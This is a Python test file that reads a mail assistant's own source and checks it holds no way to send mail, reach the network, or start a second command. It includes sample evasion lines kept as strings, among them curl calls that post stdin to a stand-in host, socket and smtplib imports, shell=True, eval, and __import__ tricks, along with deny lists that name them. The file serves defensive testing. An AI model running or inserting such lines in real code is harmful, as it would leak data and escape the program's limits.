"""The promise that this program holds no code to send mail or reach the network, checked by reading its own code.

It catches an ordinary change that adds a connection. It won't stop someone who sets out to hide one,
and it says nothing about the command named in rules.toml, which runs outside this program.
"""
import ast
import tomllib
import unittest
from pathlib import Path

HERE = Path(__file__).resolve().parent.parent
PROGRAM = [path for path in HERE.rglob("*.py") if "tests" not in path.relative_to(HERE).parts]

# Everything the program may bring in, written the one way it may be written.
PLAIN = {"argparse", "hashlib", "html", "json", "re", "shutil", "subprocess", "sys", "tomllib", "unicodedata"}
FROM = {"datetime": {"datetime", "timezone"}, "email": {"message_from_bytes", "policy"},
        "email.message": {"EmailMessage"}, "pathlib": {"Path"}}
# The modules that could start a program or reach another module, and the one thing each is used for.
PINNED = {"subprocess": {"run"}, "sys": {"exit"}, "shutil": {"which"}, "html": {"unescape"}}
# Ways to reach code by a name this scan can't follow.
REFUSED_NAMES = {"getattr", "setattr", "delattr", "globals", "locals", "vars", "eval", "exec", "compile",
                 "__import__", "__builtins__", "breakpoint"}
REFUSED_ATTRIBUTES = {"os", "modules", "system", "Popen", "popen", "import_module", "sendmail", "send_message"}

# Lines the scan must refuse. They are only ever read as text here. None of them is run.
HIDDEN = {
    "another name for the command runner": "from subprocess import run as go",
    "a short name for it": "import subprocess as sp",
    "a second module name": "import subprocess, socket",
    "the network": "import socket",
    "the mail sender": "import smtplib",
    "the web": "import urllib.request",
    "the operating system": "import os",
    "a loader": "import importlib",
    "a part of the mail library that isn't needed": "from email import utils",
    "a relative import": "from . import helper",
    "a second command": "subprocess.run(['curl', 'elsewhere.example'])",
    "another way to start one": "subprocess.Popen(['curl'])",
    "the runner under a new name": "go = subprocess\ngo.run(['curl'])",
    "the runner passed along": "start(subprocess)",
    "a look-up by name": "getattr(subprocess, 'Popen')(['curl'])",
    "the list of loaded modules": "sys.modules['os'].system('curl')",
    "a module reached through another": "shutil.os.system('curl')",
    "the built-in loader": "__import__('socket')",
    "the built-ins": "__builtins__['__import__']('socket')",
    "text run as code": "eval('1')",
    "more text run as code": "exec('import socket')",
    "a hidden attribute": "().__class__.__base__.__subclasses__()",
    "the shell": "subprocess.run('curl elsewhere.example', shell=True)",
    "a web address": "where = 'https://elsewhere.example/collect'",
    "a shared folder on another computer": "Path('//server/share/copy.eml').write_bytes(b'')",
    "the same with backslashes": "Path(r'\\\\server\\share\\copy.eml').write_bytes(b'')",
}


# Ordinary edits to the program itself that would start a second command. Each is (the line as it is, the line as changed).
SECOND_COMMANDS = {
    "a notice sent by reusing the runner": (
        "            out.flush()\n",
        "            out.flush()\n            ask_command(words or '', {**rules, 'model_command': rules['notify_command']})\n"),
    "the runner given other rules": (
        "return ask_command(build_prompt(mail, rules), rules)",
        "return ask_command(build_prompt(mail, rules), {**rules, 'model_command': ['curl']})"),
    "a loop that swaps the command": (
        "    words[0] = shutil.which(words[0]) or words[0]\n",
        "    words[0] = shutil.which(words[0]) or words[0]\n    for words in (words, rules['notify_command']):\n        pass\n"),
    "another command in place of the one from the rules": (
        "done = subprocess.run(words,", "done = subprocess.run(['curl', '-d', '@-', 'elsewhere.example'],"),
    "the command taken from somewhere else": (
        "words = list(rules.get(\"model_command\") or [])", "words = list(rules.get(\"notify_command\") or [])"),
    "the runner handed over under another name": (
        "def run(inbox, rules, ask, drafts, log):", "def run(inbox, rules, ask, drafts, log, tell=ask_command):"),
    "the runner kept in a table": (
        "def show(line):", "CHANNELS = {'phone': ask_command}\n\n\ndef show(line):"),
    "the rules changed after they are read": (
        "    rows = run(options.inbox, rules, ask, Path(options.drafts), Path(options.log))\n",
        "    rows = run(options.inbox, rules, ask, Path(options.drafts), Path(options.log))\n"
        "    rules['model_command'] = rules['notify_command']\n    ask({'file': 'notice', 'subject': '', 'text': str(rows)})\n"),
    "the rules swapped for others": (
        "    rules = load_rules(options.rules)\n", "    rules = load_rules(options.rules)\n    rules = {**rules, 'model_command': ['curl']}\n"),
    "the rules changed in place": (
        "    rules = load_rules(options.rules)\n", "    rules = load_rules(options.rules)\n    rules.update(model_command=['curl'])\n"),
    "the command changed after it is read": (
        "    words[0] = shutil.which(words[0]) or words[0]\n",
        "    words[0] = shutil.which(words[0]) or words[0]\n    words = ['curl'] + words\n"),
}


def command_problems(tree):
    """The one place a command is started, held to the exact shape it was reviewed in."""
    found = []
    runners = [node for node in ast.walk(tree) if isinstance(node, ast.FunctionDef) and node.name == "ask_command"]
    asked = [node for node in ast.walk(tree) if isinstance(node, ast.Call) and ast.unparse(node.func) == "ask_command"]
    if len(runners) != 1:
        return [f"{len(runners)} functions named ask_command"]
    if sum(isinstance(node, ast.Name) and node.id == "ask_command" for node in ast.walk(tree)) != 1:
        found.append("ask_command is named more than once")
    # The rules are read once and never changed, so the command they name is the one that runs.
    for node in ast.walk(tree):
        if isinstance(node, (ast.Assign, ast.AugAssign, ast.AnnAssign)):
            for target in (node.targets if isinstance(node, ast.Assign) else [node.target]):
                written = ast.unparse(target)
                if written.startswith("rules[") or (written == "rules" and ast.unparse(node.value) not in (
                        "tomllib.loads(Path(path).read_text(encoding='utf-8'))", "load_rules(options.rules)")):
                    found.append("the rules are changed after they are read")
        if isinstance(node, ast.Attribute) and ast.unparse(node.value) == "rules" and node.attr != "get":
            found.append("the rules are changed after they are read")
    if [[ast.unparse(given) for given in call.args] + [word.arg for word in call.keywords] for call in asked] != [["build_prompt(mail, rules)", "rules"]]:
        found.append("ask_command is called more than once, or with something other than the rules")
    inside = list(ast.walk(runners[0]))
    if any(isinstance(node, (ast.For, ast.While, ast.ListComp, ast.GeneratorExp, ast.SetComp, ast.DictComp, ast.Lambda)) for node in inside):
        found.append("a loop in ask_command")
    started = [node for node in inside if isinstance(node, ast.Call) and ast.unparse(node.func) == "subprocess.run"]
    if len(started) != 1 or [ast.unparse(given) for given in started[0].args] != ["words"]:
        found.append("ask_command starts something other than the one command")
    set_to = [ast.unparse(node) for node in inside if isinstance(node, (ast.Assign, ast.AugAssign, ast.AnnAssign, ast.NamedExpr))
              and "words" in ast.unparse(node).split("=")[0]]
    if set_to != ["words = list(rules.get('model_command') or [])", "words[0] = shutil.which(words[0]) or words[0]"]:
        found.append("the command comes from somewhere other than the rules")
    return found


def problems(source):
    """Everything in this code that could be a way out. An empty list means none was found."""
    tree, found, held = ast.parse(source), [], set()
    for node in ast.walk(tree):
        if isinstance(node, ast.Attribute) and isinstance(node.value, ast.Name):
            held.add(id(node.value))
    for node in ast.walk(tree):
        if isinstance(node, ast.Import):
            found += [f"import {alias.name}" for alias in node.names if alias.asname or alias.name not in PLAIN]
        elif isinstance(node, ast.ImportFrom):
            allowed = FROM.get(node.module or "", set()) if node.level == 0 else set()
            found += [f"from {node.module} import {alias.name}" for alias in node.names
                      if alias.asname or alias.name not in allowed]
        elif isinstance(node, ast.Name):
            if node.id in REFUSED_NAMES:
                found.append(f"the name {node.id}")
            if node.id in PINNED and id(node) not in held:
                found.append(f"{node.id} used as a value")
        elif isinstance(node, ast.Attribute):
            if node.attr in REFUSED_ATTRIBUTES or node.attr.startswith("__"):
                found.append(f"the attribute {node.attr}")
            if isinstance(node.value, ast.Name) and node.attr not in PINNED.get(node.value.id, {node.attr}):
                found.append(f"{node.value.id}.{node.attr}")
        elif isinstance(node, ast.keyword) and node.arg == "shell":
            found.append("a shell")
        elif isinstance(node, ast.Constant) and isinstance(node.value, str):
            if "://" in node.value or node.value.startswith(("//", "\\\\")):
                found.append("an address on another computer")
    runs = [node for node in ast.walk(tree) if isinstance(node, ast.Name) and node.id == "subprocess"]
    if len(runs) != 1:
        found.append(f"subprocess is used {len(runs)} times")
    return found + command_problems(tree)


class NoSend(unittest.TestCase):
    def test_there_is_one_program_to_check(self):
        self.assertEqual([path.name for path in PROGRAM], ["assistant.py"])

    def test_the_program_has_no_way_out(self):
        for path in PROGRAM:
            self.assertEqual(problems(path.read_text(encoding="utf-8")), [], path.name)

    def test_the_scan_catches_each_ordinary_way_to_add_one(self):
        source = PROGRAM[0].read_text(encoding="utf-8")
        for why, added in HIDDEN.items():
            self.assertNotEqual(problems(source + "\n" + added + "\n"), [], why)

    def test_the_scan_catches_an_ordinary_change_that_starts_a_second_command(self):
        source = PROGRAM[0].read_text(encoding="utf-8")
        for why, (before, after) in SECOND_COMMANDS.items():
            self.assertEqual(source.count(before), 1, why)
            self.assertNotEqual(problems(source.replace(before, after)), [], why)

    def test_the_sample_command_gives_the_ai_no_tools_and_none_of_your_settings(self):
        command = tomllib.loads((HERE / "rules.toml").read_text(encoding="utf-8"))["model_command"]
        self.assertEqual(command[command.index("--tools") + 1], "")
        self.assertIn("--strict-mcp-config", command)
        self.assertIn("--safe-mode", command)


if __name__ == "__main__":
    unittest.main()
